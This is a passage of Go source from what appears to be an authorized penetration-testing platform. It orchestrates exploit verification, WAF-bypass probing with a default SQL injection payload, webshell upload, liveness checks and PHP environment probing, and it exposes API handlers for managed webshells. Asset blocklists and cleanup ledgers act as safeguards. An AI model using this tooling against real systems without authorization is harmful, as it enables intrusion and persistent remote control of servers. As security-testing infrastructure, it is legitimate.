	// list and counts, otherwise the scan tab keeps reporting zero even though
	// the deep-dive tab shows a confirmed issue.
	if r.task.ScanTaskID != nil {
		if err := r.pg.LinkScanTaskResult(*r.task.ScanTaskID, id, db.ScanTaskResult{
			TemplateID: rec.TemplateID,
			Name:       rec.Name,
			Severity:   strings.ToLower(rec.Severity),
			Host:       r.task.Target,
			MatchedAt:  displayOr(rec.Target, r.task.Target),
			Type:       displayOr(rec.Mode, r.task.Kind),
			Curl:       rec.Curl,
			Extracted:  rec.Extracted,
			Raw: map[string]any{
				"source":       "deep",
				"deep_task_id": r.task.ID,
				"verdict":      rec.Verdict,
			},
		}); err != nil {
			r.logf("exploit", "关联扫描结果失败 %s: %v", rec.TemplateID, err)
		}
	}
	// 查 POC 模板自带 description，用于报告影响与危害段落。
	pocDesc := ""
	if rec.TemplateID != "" {
		if tpls, err := r.pg.POCTemplatesByTemplateIDs([]string{rec.TemplateID}); err == nil && len(tpls) > 0 {
			pocDesc = tpls[0].Description
		}
	}
	autoReport := report.BuildFindingReport(report.FindingReportInput{
		FindingID:       id,
		Name:            rec.Name,
		VulnClass:       rec.TemplateID,
		Severity:        rec.Severity,
		Status:          db.FindingPending,
		Summary:         summary,
		Evidence:        rec.Evidence,
		TaskDescription: fmt.Sprintf("#%d %s", r.task.ID, r.task.Name),
		Source:          fmt.Sprintf("深度利用任务 #%d（%s，模板 %s）", r.task.ID, rec.Mode, rec.TemplateID),
		TemplateID:      rec.TemplateID,
		Host:            rec.Target,
		MatchedAt:       rec.Target,
		Type:            rec.Mode,
		Curl:            rec.Curl,
		Extracted:       rec.Extracted,
		HTTPRequest:     req,
		HTTPResponse:    resp,
		POCDescription:  pocDesc,
		GeneratedAt:     time.Now(),
	})
	if err := r.pg.SetFindingHTTPArtifactsAndAutoReport(id, req, resp, autoReport); err != nil {
		r.logf("exploit", "保存原始 HTTP/报告失败 %s: %v", rec.TemplateID, err)
	}
	return id
}

// attachHitExchanges binds every request/response nuclei recorded for one hit to
// the findings it produced. A template that needs several requests to prove
// itself — upload a shell then call it, inject then read the row back — only
// reports the exchange its matcher fired on, so without the sequence the finding
// shows the last check and hides the request that actually abused the flaw.
func (r *deepRun) attachHitExchanges(res scanner.NucleiResult, ids []int64) {
	store := r.s.evidenceStore()
	if store == nil || res.TemplateID == "" || len(res.Exchanges) < 2 || len(ids) == 0 {
		return
	}
	raws := make([]evidence.RawExchange, 0, len(res.Exchanges))
	for _, ex := range res.Exchanges {
		req := cleanHTTPText(ex.Request, maxStoredHTTPRequest)
		if strings.TrimSpace(req) == "" {
			continue
		}
		role, note := "supporting", "模板复现序列中的报文"
		if ex.Request == res.Request && ex.Response == res.Response {
			role, note = "proof", "nuclei 命中的验证报文"
		}
		raws = append(raws, evidence.RawExchange{
			Request:  req,
			Response: cleanHTTPText(ex.Response, maxStoredHTTPResponse),
			Role:     role,
			Note:     note,
		})
	}
	if len(raws) < 2 {
		return
	}
	for _, id := range ids {
		if id <= 0 {
			continue
		}
		if err := store.SaveRawExchanges(r.ctx, id, raws); err != nil {
			r.logf("evidence", "保存发现 #%d 的复现报文序列失败 %s: %v", id, res.TemplateID, err)
		}
	}
}

// rawHTTPResponse reconstructs the wire response for hand-written requests; the
// deep client captures headers and body separately.
func rawHTTPResponse(resp scanner.DeepResponse) string {
	if resp.StatusCode == 0 && resp.Error != "" {
		return ""
	}
	var b strings.Builder
	fmt.Fprintf(&b, "HTTP/1.1 %d %s\r\n", resp.StatusCode, http.StatusText(resp.StatusCode))
	keys := make([]string, 0, len(resp.Headers))
	for key := range resp.Headers {
		keys = append(keys, key)
	}
	sort.Strings(keys)
	for _, key := range keys {
		for _, value := range resp.Headers[key] {
			fmt.Fprintf(&b, "%s: %s\r\n", key, value)
		}
	}
	b.WriteString("\r\n")
	b.WriteString(resp.Body)
	return b.String()
}

func formatDeepEvidence(res scanner.NucleiResult, tpl db.POCTemplate) string {
	var b strings.Builder
	fmt.Fprintf(&b, "模板: %s (%s)\n", displayOr(tpl.Name, tpl.TemplateID), tpl.TemplateID)
	fmt.Fprintf(&b, "匹配地址: %s\n", displayOr(res.MatchedAt, res.Host))
	if len(res.Extracted) > 0 {
		fmt.Fprintf(&b, "提取结果: %s\n", strings.Join(res.Extracted, ", "))
	}
	if res.Curl != "" {
		fmt.Fprintf(&b, "curl: %s\n", res.Curl)
	}
	return b.String()
}

func stringFromRaw(raw map[string]any, key string) string {
	if raw == nil {
		return ""
	}
	if v, ok := raw[key].(string); ok {
		return v
	}
	return ""
}

func intFromRaw(raw map[string]any, key string) (int, bool) {
	if raw == nil {
		return 0, false
	}
	switch t := raw[key].(type) {
	case float64:
		return int(t), true
	case string:
		if n, err := strconv.Atoi(strings.TrimSpace(t)); err == nil {
			return n, true
		}
	}
	return 0, false
}

func truncateText(s string, limit int) string {
	if limit <= 0 || len(s) <= limit {
		return s
	}
	return s[:limit] + "\n...[已截断]"
}

// ---------------------------------------------------------------- WAF 绕过

func (r *deepRun) runWAFBypass(summary map[string]any) (string, string, string, map[string]any) {
	base := stringParam(r.task.Params, "base_url")
	if base == "" {
		base = strings.TrimSpace(r.task.Target)
	}
	if base == "" {
		return "failed", "failed", "缺少目标地址", summary
	}
	path := stringParam(r.task.Params, "path")
	if path == "" {
		path = "/"
	}
	param := stringParam(r.task.Params, "param")
	payload := stringParam(r.task.Params, "payload")
	if payload == "" {
		payload = "' union select 1,2,3--"
	}
	keywords := stringSliceParam(r.task.Params, "keywords")

	client := r.newDeepClient(15 * time.Second)
	r.logf("waf", "探测 WAF: %s", base)
	det := scanner.DetectWAF(r.ctx, client, base)
	summary["waf_detected"] = det.Detected
	summary["waf_vendor"] = det.Vendor
	summary["waf_blocked"] = det.Blocked
	summary["evidence"] = det.Evidence
	r.logf("waf", "WAF 识别: %s（拦截=%v，证据 %d 条）", displayOr(det.Vendor, "未识别"), det.Blocked, len(det.Evidence))
	if !det.Detected && boolParam(r.task.Params, "only_if_detected") {
		summary["skipped"] = true
		summary["skip_reason"] = "未检测到 WAF，跳过变形测试"
		r.logf("waf", "未检测到 WAF，跳过变形测试")
		return "done", "done", "", summary
	}

	variants := scanner.BuildBypassVariants(path, param, payload)
	if strings.TrimSpace(param) == "" {
		r.logf("waf", "参数名为空：载荷无处安放，%d 种变形记为 unsupported 且不发起请求，只发送基线对照", len(variants)-1)
	}
	cfg := scanner.DefaultBypassConfig()
	cfg.MaxAttempts = intParam(r.task.Params, "max_attempts", cfg.MaxAttempts)
	cfg.MaxConsecutiveBlocked = intParam(r.task.Params, "max_consecutive_blocked", cfg.MaxConsecutiveBlocked)
	cfg.MaxConsecutiveErrors = intParam(r.task.Params, "max_consecutive_errors", cfg.MaxConsecutiveErrors)
	if mode := stringParam(r.task.Params, "bypass_mode"); mode != "" {
		cfg.Mode = mode
	}
	r.logf("waf", "开始绕过测试：%d 种变形（模式 %s，预算 %d，连拦/连错止损 %d/%d）",
		len(variants), cfg.Mode, cfg.MaxAttempts, cfg.MaxConsecutiveBlocked, cfg.MaxConsecutiveErrors)
	run := scanner.RunBypassProbes(r.ctx, client, base, variants, keywords, cfg)
	bypassed, blocked, unsupported := 0, 0, 0
	for _, p := range run.Probes {
		switch p.Verdict {
		case "bypassed":
			bypassed++
		case "blocked":
			blocked++
		case "unsupported":
			unsupported++
		}
		note := p.Note
		// A "bypassed" probe is only evidence that the payload reached the
		// target; an interception/captcha page may coincidentally echo the
		// keyword. Tag it so nobody reads this as a confirmed vulnerability.
		if p.Verdict == "bypassed" {
			note = note + "；需对照重放确认非拦截/验证码页假命中"
		}
		rec := db.WAFBypassResult{
			TaskID:          r.task.ID,
			Target:          base,
			WAFDetected:     det.Detected,
			WAFVendor:       det.Vendor,
			Variant:         p.Name,
			VariantDesc:     p.Desc,
			Method:          p.Method,
			Path:            p.Path,
			Verdict:         p.Verdict,
			Note:            note,
			RespLength:      p.Length,
			Attempt:         p.Attempt,
			StopReason:      p.StopReason,
			BlockFeature:    run.BlockFeature,
			FinalVerdict:    run.FinalVerdict,
			BaselineBlocked: run.BaselineBlocked,
		}
		if p.StatusCode > 0 {
			code := p.StatusCode
			rec.StatusCode = &code
		}
		if _, err := r.pg.AddWAFBypassResult(rec); err != nil {
			r.logf("waf", "写入结果失败 %s: %v", p.Name, err)
		}
	}
	summary["variants"] = len(run.Probes)
	summary["bypassed"] = bypassed
	summary["blocked"] = blocked
	summary["unsupported"] = unsupported
	summary["baseline_blocked"] = run.BaselineBlocked
	summary["block_feature"] = run.BlockFeature
	summary["attempts"] = run.Attempts
	summary["stop_reason"] = run.StopReason
	summary["final_verdict"] = run.FinalVerdict
	summary["bypass_mode"] = run.Mode
	summary["bypass_review"] = verdict.BypassReview().Checks
	// 置信度旁路（P10）：WAF 绕过回显即使包含关键词，也只是推断证据而非亲眼观测，
	// 不进正式报告正文。Assess 的 confirmed/needs_review 二值语义不受影响。
	summary["bypass_confidence"] = verdict.AssessConfidence(verdict.Observation{
		TemplateID: "waf-bypass",
		Name:       "waf_bypass",
		Type:       "http",
		StatusCode: 200,
	})
	r.setProgress("waf", map[string]any{"bypassed": bypassed, "blocked": blocked})
	r.logf("waf", "绕过测试完成：%d 种变形可绕过，%d 种被拦截，%d 种无法安放载荷；尝试 %d 次，停止原因 %q",
		bypassed, blocked, unsupported, run.Attempts, run.StopReason)
	return "done", "done", "", summary
}

// ---------------------------------------------------------------- Webshell 注入

func (r *deepRun) runWebshellInject(summary map[string]any) (string, string, string, map[string]any) {
	uploadURL := stringParam(r.task.Params, "upload_url")
	if uploadURL == "" {
		return "failed", "failed", "缺少上传地址", summary
	}
	landURL := stringParam(r.task.Params, "land_url")
	fieldName := stringParam(r.task.Params, "field_name")
	fileName := stringParam(r.task.Params, "file_name")
	extra := mapParam(r.task.Params, "extra")
	headers := mapParam(r.task.Params, "headers")
	protocol := strings.ToLower(stringParam(r.task.Params, "protocol"))
	if protocol != scanner.ShellProtocolLegacy {
		protocol = scanner.ShellProtocolV2
	}

	// shell_type 留空时自动选型：显式指定 > 落地扩展名 > 上传入口扩展名 >
	// 目标指纹 > 默认 php。选型只决定用哪个模板，不碰授权判断。
	shellType, typeReason := resolveShellType(r.pg,
		stringParam(r.task.Params, "shell_type"), landURL, uploadURL, r.task.Target)
	summary["shell_type"] = shellType
	summary["shell_type_reason"] = typeReason

	var payload scanner.ShellPayload
	var sealedSecret string
	if protocol == scanner.ShellProtocolV2 {
		var err error
		payload, sealedSecret, err = r.s.newV2ShellMaterial(shellType, 1)
		if err != nil {
			return "failed", "failed", "生成加密 webshell 载荷失败: " + err.Error(), summary
		}
	} else {
		password := stringParam(r.task.Params, "password")
		if password == "" {
			generated, gerr := scanner.GenerateShellPassword()
			if gerr != nil {
				return "failed", "failed", "生成 webshell 口令失败: " + gerr.Error(), summary
			}
			password = generated
		}
		var err error
		payload, err = scanner.BuildShellPayload(shellType, password)
		if err != nil {
			return "failed", "failed", err.Error(), summary
		}
	}
	if fileName == "" && landURL != "" {
		if u, err := url.Parse(landURL); err == nil {
			if base := path.Base(u.Path); base != "." && base != "/" && base != "" {
				fileName = base
			}
		}
	}
	if fileName != "" {
		payload.Filename = fileName
	}
	summary["upload_url"] = uploadURL
	summary["land_url"] = landURL
	summary["file_name"] = payload.Filename
	summary["protocol"] = payload.Protocol
	summary["payload_sha256"] = payload.SHA256
	client := r.newDeepClient(20 * time.Second)

	// P18：注入前探测落地路径，发现已有文件/可疑内容就不覆盖——那是授权方
	// 可能已有的资产，覆盖后无法自动恢复。明确 404 才判为可安全投放；其余
	// 一律保守当作占用，报出并落一条待人工冲突记录（审批/台账闭环，不替代 guard）。
	if strings.TrimSpace(landURL) != "" {
		marker, occupied, detail := scanner.ProbeWebshellLanding(r.ctx, client, landURL, headers)
		summary["land_probe_marker"] = marker
		summary["land_probe_detail"] = detail
		if occupied {
			taskID := r.task.ID
			conflictID, cerr := r.pg.AddWebshellDeployConflict(&taskID, landURL, uploadURL, marker, detail)
			if cerr != nil {
				r.logf("inject", "落地冲突记录失败（仍不覆盖）: %v", cerr)
			}
			summary["deploy_conflict_id"] = conflictID
			summary["deploy_conflict"] = true
			msg := "落地路径 " + landURL + " 探测命中已有文件/可疑内容（" + marker + "），未覆盖，已转人工核对授权方资产"
			r.logf("inject", "%s（冲突记录 #%d）", msg, conflictID)
			return "blocked", "blocked", msg, summary
		}
	}

	fieldName, extra = r.probeUploadFormFields(client, uploadURL, fieldName, extra, headers, summary)
	r.logf("inject", "上传 webshell 到 %s（协议 %s，类型 %s，文件 %s，字段 %q）", uploadURL, payload.Protocol, payload.Type, payload.Filename, displayOr(fieldName, "raw"))
	res := scanner.UploadWebshell(r.ctx, client, uploadURL, fieldName, payload.Filename, []byte(payload.Content), extra, headers)
	summary["upload_status"] = res.StatusCode
	summary["upload_success"] = res.Success
	if !res.Success {
		summary["upload_note"] = res.Note
		r.logf("inject", "上传失败: %s", res.Note)
		return "failed", "failed", "webshell 上传失败: " + res.Note, summary
	}
	r.logf("inject", "上传完成（HTTP %d）", res.StatusCode)

	alive, note := false, "未提供落地地址，跳过存活验证"
	if landURL != "" {
		alive, note = scanner.CheckShellAlive(r.ctx, client, landURL, payload)
		if !alive {
			// 上传接口返回 200 只代表页面响应成功；部分应用在响应后才写盘或
			// 经重写规则分发，立即访问 404。短暂等待后重试一次再下结论。
			select {
			case <-r.ctx.Done():
			case <-time.After(800 * time.Millisecond):
				var retryNote string
				if alive, retryNote = scanner.CheckShellAlive(r.ctx, client, landURL, payload); alive {
					note = retryNote + "（重试后验证成功）"
				} else {
					note = retryNote + "；上传接口返回成功但落地地址不可用，请核对 file_name 与落地路径是否一致"
				}
			}
		}
		r.logf("inject", "落地验证 %s: %s", landURL, note)
	}
	name := displayOr(stringParam(r.task.Params, "name"), payload.Filename)
	in := db.WebshellInput{
		Name:          name,
		URL:           landURL,
		ShellType:     payload.Type,
		Protocol:      payload.Protocol,
		Password:      payload.Password,
		Secret:        sealedSecret,
		Carrier:       payload.Carrier,
		PayloadSHA256: payload.SHA256,
		KeyVersion:    payload.KeyVersion,
		Target:        displayOr(r.task.Target, uploadURL),
		Source:        "inject",
		TaskID:        &r.task.ID,
		Note:          truncateText(res.Response, 2000),
	}
	// The upload already replaced whatever sat at landURL, so a record for that
	// address is now describing a payload that is gone. Inserting a second row
	// would strand it: bound sessions keep the dead key, and evacuation deletes
	// the wrong file. Re-point the existing row instead and say so in the report.
	existing := findRegisteredWebshell(r.pg, landURL)
	var ws *db.Webshell
	var err error
	if existing != nil {
		ws, err = r.s.reclaimRegisteredWebshell(r.pg, existing, in, uploadURL)
		summary["superseded_webshell_id"] = existing.ID
		summary["superseded_payload_sha256"] = existing.PayloadSHA256
		if existing.TaskID != nil && *existing.TaskID != r.task.ID {
			summary["superseded_task_id"] = *existing.TaskID
		}
		r.logf("inject", "落地地址 %s 上原有壳 #%d，本次上传覆盖了该文件：记录改为描述新载荷，旧壳的受管资源台账按覆盖释放",
			landURL, existing.ID)
	} else {
		ws, err = r.s.storeManagedWebshell(r.pg, in, uploadURL, landURL)
	}
	if err != nil {
		return "failed", "failed", "写入 webshell 记录失败: " + err.Error(), summary
	}
	status := "unknown"
	if alive {
		status = "alive"
	}
	if err := r.pg.UpdateWebshellState(ws.ID, status, "", res.Note); err != nil {
		r.logf("inject", "更新 webshell 状态失败: %v", err)
	}
	summary["webshell_id"] = ws.ID
	summary["alive"] = alive
	if existing != nil {
		note = fmt.Sprintf("原壳 #%d 的落地文件被本次上传覆盖，记录已改为描述新载荷（旧载荷 sha256=%s）；绑在壳 #%d 上的会话会改用新密钥。%s",
			existing.ID, displayOr(existing.PayloadSHA256, "未记录"), existing.ID, note)
	}
	summary["note"] = note
	// E3：PHP 壳投放后立刻读一次运行时环境。用探测到的事实决定「这个壳能干什么」，
	// 而不是等操作员发命令时才发现 disable_functions 把壳废了。探测失败只记证据，
	// 不把已成功的投放判成失败。
	if landURL != "" && strings.EqualFold(payload.Type, "php") && payload.Protocol == scanner.ShellProtocolV2 {
		if env, envErr := scanner.QueryShellInfo(r.ctx, client, landURL, payload); envErr == nil {
			assessed := scanner.AssessShellEnv(env)
			if raw, mErr := json.Marshal(assessed); mErr == nil {
				if err := r.pg.UpdateWebshellPHPEnv(ws.ID, raw); err != nil {
					r.logf("inject", "写入 PHP 环境失败: %v", err)
				}
			}
			summary["php_env"] = assessed
			if len(assessed.Warnings) > 0 {
				r.logf("inject", "PHP 环境：%s；%s", displayOr(assessed.PHPVersion, "unknown"),
					strings.Join(assessed.Warnings, "；"))
			} else {
				r.logf("inject", "PHP 环境：%s（%s），命令执行与文件管理可用",
					displayOr(assessed.PHPVersion, "unknown"), displayOr(assessed.SAPI, "unknown"))
			}
		} else {
			probeNote := map[string]string{"probe_error": envErr.Error()}
			if raw, mErr := json.Marshal(probeNote); mErr == nil {
				_ = r.pg.UpdateWebshellPHPEnv(ws.ID, raw)
			}
			summary["php_env_error"] = envErr.Error()
			r.logf("inject", "PHP 环境探测失败（不视为投放失败）: %v", envErr)
		}
	}
	r.setProgress("inject", map[string]any{"webshell_id": ws.ID, "alive": alive})
	return "done", "done", "", summary
}

// probeUploadFormFields fetches the upload page and folds the controls its form
// would submit (submit button, hidden CSRF token, ...) into the upload request.
// Legacy handlers commonly answer 200 without storing anything when those
// fields are missing, which made uploads look successful but land 404.
func (r *deepRun) probeUploadFormFields(client *scanner.DeepClient, uploadURL, fieldName string, extra, headers map[string]string, summary map[string]any) (string, map[string]string) {
	resp := client.Do(r.ctx, scanner.DeepRequest{Method: http.MethodGet, URL: uploadURL, Headers: headers, Timeout: 15 * time.Second})
	if resp.Error != "" || resp.StatusCode >= 400 || resp.Body == "" {
		return fieldName, extra
	}
	form := scanner.ParseUploadFormFields(resp.Body)
	name, merged, added := scanner.MergeUploadFormFields(fieldName, extra, form)
	if name != fieldName {
		r.logf("inject", "上传页文件字段为 %q，已替代 %q", name, fieldName)
	}
	if len(added) > 0 {
		r.logf("inject", "上传页要求附加表单字段 %s，已自动携带", strings.Join(added, ", "))
		summary["upload_form_fields"] = added
	}
	return name, merged
}

// ---------------------------------------------------------------- HTTP API

// shellAllowed rejects a webshell URL that hits the global asset blocklist.
// The webshell endpoints talk to arbitrary URLs, so they need the same gate
// the scan pipeline applies.
func shellAllowed(pg *db.DB, rawURL string) (string, bool) {
	rawURL = strings.TrimSpace(rawURL)
	if rawURL == "" {
		return "", true
	}
	t, err := scanner.ParseTarget(rawURL)
	if err != nil {
		return "", true
	}
	rules, err := pg.ListAssetInterceptRules()
	if err != nil {
		return "加载资产拦截规则失败: " + err.Error(), false
	}
	if reason, blocked := scanTargetBlockReason(rules, []scanner.Target{t}); blocked {
		return reason, false
	}
	return "", true
}

// listDeepTasks returns the deep-exploitation task list.
func (s *Server) listDeepTasks(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	q := r.URL.Query()
	tasks, total, err := pg.ListDeepTasks(q.Get("kind"), atoiDefault(q.Get("limit"), 50), atoiDefault(q.Get("offset"), 0))
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	for _, t := range tasks {
		t.Log = ""
	}
	writeJSON(w, 200, map[string]any{"tasks": tasks, "total": total})
}

// createDeepTask queues a deep-exploitation task.
func (s *Server) createDeepTask(w http.ResponseWriter, r *http.Request) {
	r.Body = http.MaxBytesReader(w, r.Body, 1<<20)
	var req db.DeepTaskInput
	if err := decode(r, &req); err != nil {
		writeErr(w, 400, "请求格式错误")
		return
	}
	req.Kind = strings.ToLower(strings.TrimSpace(req.Kind))
	switch req.Kind {
	case db.DeepTaskVerify, db.DeepTaskExploit, db.DeepTaskWAFBypass, db.DeepTaskWebshellInject,
		db.DeepTaskSQLiProbe, db.DeepTaskXSSProbe, db.DeepTaskLogicProbe, db.DeepTaskRCE:
	default:
		writeErr(w, 400, "任务类型必须是 verify、exploit、waf_bypass、webshell_inject、sqli_probe、xss_probe、logic_probe 或 rce_verify")
		return
	}
	req.Target = strings.TrimSpace(req.Target)
	if req.Target == "" {
		writeErr(w, 400, "缺少目标地址")
		return
	}
	if req.Params == nil {
		req.Params = map[string]any{}
	}
	pg := s.pg(w)
	if pg == nil {
		return
	}
	rules, err := pg.ListAssetInterceptRules()
	if err != nil {
		writeErr(w, 500, "加载资产拦截规则失败: "+err.Error())
		return
	}
	probe := &deepRun{s: s, pg: pg, task: &db.DeepTask{Kind: req.Kind, Target: req.Target, Params: req.Params}}
	if reason, blocked := scanTargetBlockReason(rules, probe.targets()); blocked {
		writeErr(w, 400, "目标命中资产拦截规则，已拒绝创建："+reason)
		return
	}
	req.Name = strings.TrimSpace(req.Name)
	if req.Name == "" {
		req.Name = deepTaskLabel(req.Kind) + " " + req.Target
	}
	task, err := pg.CreateDeepTask(req)
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	if s.deepMgr != nil {
		s.deepMgr.wakeup()
	}
	writeJSON(w, 201, task)
}

func deepTaskLabel(kind string) string {
	switch kind {
	case db.DeepTaskVerify:
		return "漏洞验证"
	case db.DeepTaskExploit:
		return "漏洞利用"
	case db.DeepTaskWAFBypass:
		return "WAF 绕过"
	case db.DeepTaskWebshellInject:
		return "Webshell 注入"
	case db.DeepTaskSQLiProbe:
		return "SQL 注入专项验证"
	case db.DeepTaskXSSProbe:
		return "XSS 专项验证"
	case db.DeepTaskLogicProbe:
		return "逻辑漏洞专项探测"
	case db.DeepTaskRCE:
		return "RCE 阶梯验证"
	default:
		return "深度利用"
	}
}

// getDeepTask returns one deep task with its records.
func (s *Server) getDeepTask(w http.ResponseWriter, r *http.Request) {
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "无效的任务 ID")
		return
	}
	pg := s.pg(w)
	if pg == nil {
		return
	}
	task, err := pg.GetDeepTask(id)
	if errors.Is(err, db.ErrDeepTaskNotFound) {
		writeErr(w, 404, "深度利用任务不存在")
		return
	}
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	out := map[string]any{"task": task}
	if records, err := pg.ListExploitRecords(id); err == nil {
		out["records"] = records
	}
	if results, err := pg.ListWAFBypassResults(id); err == nil {
		out["waf_results"] = results
	}
	if task != nil && task.Summary != nil {
		wafKeys := []string{"baseline_blocked", "block_feature", "attempts", "stop_reason", "final_verdict", "bypassed", "blocked", "variants"}
		wafSummary := map[string]any{}
		for _, k := range wafKeys {
			if v, ok := task.Summary[k]; ok {
				wafSummary[k] = v
			}
		}
		if len(wafSummary) > 0 {
			out["waf_summary"] = wafSummary
		}
	}
	writeJSON(w, 200, out)
}

// deleteDeepTask removes a finished deep task.
func (s *Server) deleteDeepTask(w http.ResponseWriter, r *http.Request) {
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "无效的任务 ID")
		return
	}
	pg := s.pg(w)
	if pg == nil {
		return
	}
	ok2, err := pg.DeleteDeepTask(id)
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	if !ok2 {
		writeErr(w, 400, "任务仍在执行，无法删除")
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

// cancelDeepTask stops a queued or running deep task.
func (s *Server) cancelDeepTask(w http.ResponseWriter, r *http.Request) {
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "无效的任务 ID")
		return
	}
	pg := s.pg(w)
	if pg == nil {
		return
	}
	ok2, err := pg.CancelDeepTask(id)
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	if !ok2 {
		writeErr(w, 400, "任务已结束，无法停止")
		return
	}
	if s.deepMgr != nil {
		s.deepMgr.cancelTask(id)
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

// listWebshells returns the managed webshells.
func (s *Server) listWebshells(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	q := r.URL.Query()
	shells, total, err := pg.ListWebshells(q.Get("target"), atoiDefault(q.Get("limit"), 50), atoiDefault(q.Get("offset"), 0))
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"webshells": shells, "total": total})
}

// buildWebshellMaterial fills the protocol-specific columns of a webshell input
// and returns the payload the platform will speak to that shell with. badRequest
// tells the HTTP layer the caller's input was wrong (400) rather than the store
// failing (500).
func (s *Server) buildWebshellMaterial(in *db.WebshellInput) (payload scanner.ShellPayload, badRequest bool, err error) {
	protocol := strings.ToLower(strings.TrimSpace(in.Protocol))
	if protocol == "" {
		if strings.TrimSpace(in.Password) != "" {
			protocol = scanner.ShellProtocolLegacy
		} else {
			protocol = scanner.ShellProtocolV2
		}
	}
	switch protocol {
	case scanner.ShellProtocolV2:
		payload, sealed, merr := s.newV2ShellMaterial(in.ShellType, 1)
		if merr != nil {
			return scanner.ShellPayload{}, true, merr
		}
		in.Protocol = scanner.ShellProtocolV2
		in.Password = ""
		in.Secret = sealed
		in.Carrier = payload.Carrier
		in.PayloadSHA256 = payload.SHA256
		in.KeyVersion = 1
		return payload, false, nil
	case scanner.ShellProtocolLegacy:
		if strings.TrimSpace(in.Password) == "" {
			return scanner.ShellPayload{}, true,
				errors.New("旧版 webshell 必须设置口令；推荐使用加密 v2（自动生成密钥，无需口令）")
		}
		payload, merr := scanner.BuildShellPayload(in.ShellType, in.Password)
		if merr != nil {
			return scanner.ShellPayload{}, true, merr
		}
		in.Protocol = scanner.ShellProtocolLegacy
		in.Password = payload.Password
		in.Secret = ""
		in.Carrier = ""
		in.PayloadSHA256 = payload.SHA256
		in.KeyVersion = 1
		return payload, false, nil
	default:
		return scanner.ShellPayload{}, true, errors.New("protocol 必须是 v2 或 legacy")
	}
}

// webshellURLTaken says a registration would create a second record for a URL
// that already carries one. It is returned instead of inserting so every caller
// has to state what it wants: a manual registration has nothing to add, while a
// re-injection genuinely replaced the file on the target and must re-point the
// existing row rather than strand it.
type webshellURLTaken struct{ Existing *db.Webshell }

func (e *webshellURLTaken) Error() string {
	if e.Existing == nil {
		return "该 webshell 地址已登记"
	}
	return fmt.Sprintf("该 webshell 地址已登记为壳 #%d（协议 %s，旧载荷 sha256=%s）",
		e.Existing.ID, displayOr(e.Existing.Protocol, "legacy"),
		displayOr(e.Existing.PayloadSHA256, "未记录"))
}

// findRegisteredWebshell returns the record that already owns rawURL, or nil.
func findRegisteredWebshell(pg *db.DB, rawURL string) *db.Webshell {
	if pg == nil {
		return nil
	}
	existing, err := pg.FindWebshellByURL(rawURL)
	if err != nil || existing == nil {
		return nil
	}
	return existing
}

// storeManagedWebshell inserts the row and puts it into the resource ledger in
// one step. Every path that produces a webshell goes through here: the ledger
// row and the task binding are what evacuation walks, so a shell stored without
// them would leave a live file on the target invisible to cleanup.
func (s *Server) storeManagedWebshell(pg *db.DB, in db.WebshellInput, uploadURL, landURL string) (*db.Webshell, error) {
	if existing := findRegisteredWebshell(pg, displayOr(in.URL, landURL)); existing != nil {
		return existing, &webshellURLTaken{Existing: existing}
	}
	shell, err := pg.CreateWebshell(in)
	if err != nil {
		return nil, err
	}
	s.registerWebshellResource(shell, uploadURL, landURL)
	return shell, nil
}

// reclaimRegisteredWebshell points the record that owns in.URL at the payload now
// sitting at that path. The id is kept on purpose: intranet sessions bind to it,
// and two ledger rows for one file would send evacuation to self-delete whichever
// payload it reaches first while the real one stays on the target — and every
// command through a session bound to the dead row would fail the MAC check.
func (s *Server) reclaimRegisteredWebshell(pg *db.DB, existing *db.Webshell, in db.WebshellInput, uploadURL string) (*db.Webshell, error) {
	if existing == nil {
		return s.storeManagedWebshell(pg, in, uploadURL, in.URL)
	}
	reason := fmt.Sprintf("壳 #%d 的落地地址被重新投放覆盖：载荷换为 sha256=%s（原 %s），密钥与指纹随新载荷更新",
		existing.ID, displayOr(in.PayloadSHA256, "未记录"), displayOr(existing.PayloadSHA256, "原载荷未记录"))
	if note := strings.TrimSpace(in.Note); note != "" {
		in.Note = reason + "；" + note
	} else {
		in.Note = reason
	}
	if err := pg.ReleaseManagedResourceByWebshell(existing.ID, reason+"；台账改由新投放接管"); err != nil {
		log.Printf("[webshell] 释放被覆盖的壳 #%d 台账: %v", existing.ID, err)
	}
	shell, err := pg.ReclaimWebshellForReinject(existing.ID, in)
	if err != nil {
		return nil, err
	}
	s.registerWebshellResource(shell, uploadURL, shell.URL)
	return shell, nil
}

// registerManagedWebshell builds the protocol material and stores the shell.
// badRequest mirrors buildWebshellMaterial so the HTTP layer can answer 400.
func (s *Server) registerManagedWebshell(pg *db.DB, in db.WebshellInput, uploadURL, landURL string) (*db.Webshell, scanner.ShellPayload, bool, error) {
	payload, badRequest, err := s.buildWebshellMaterial(&in)
	if err != nil {
		return nil, scanner.ShellPayload{}, badRequest, err
	}
	shell, err := s.storeManagedWebshell(pg, in, uploadURL, landURL)
	if err != nil {
		return nil, payload, false, err
	}
	return shell, payload, false, nil
}

// createWebshell registers a webshell by hand.
func (s *Server) createWebshell(w http.ResponseWriter, r *http.Request) {
	r.Body = http.MaxBytesReader(w, r.Body, 1<<20)
	var req db.WebshellInput
	if err := decode(r, &req); err != nil {
		writeErr(w, 400, "请求格式错误")
		return
	}
	req.URL = strings.TrimSpace(req.URL)
	if req.URL == "" {
		writeErr(w, 400, "缺少 webshell 地址")
		return
	}
	pg := s.pg(w)
	if pg == nil {
		return
	}
	if reason, allowed := shellAllowed(pg, req.URL); !allowed {
		writeErr(w, 400, "webshell 地址命中资产拦截规则，已拒绝："+reason)
		return
	}
	shell, _, badRequest, err := s.registerManagedWebshell(pg, req, req.URL, "")
	if err != nil {
		var taken *webshellURLTaken
		if errors.As(err, &taken) {
			// A hand-written entry that repeats a URL the platform already manages
			// would put a key on that path which the file there does not answer to.
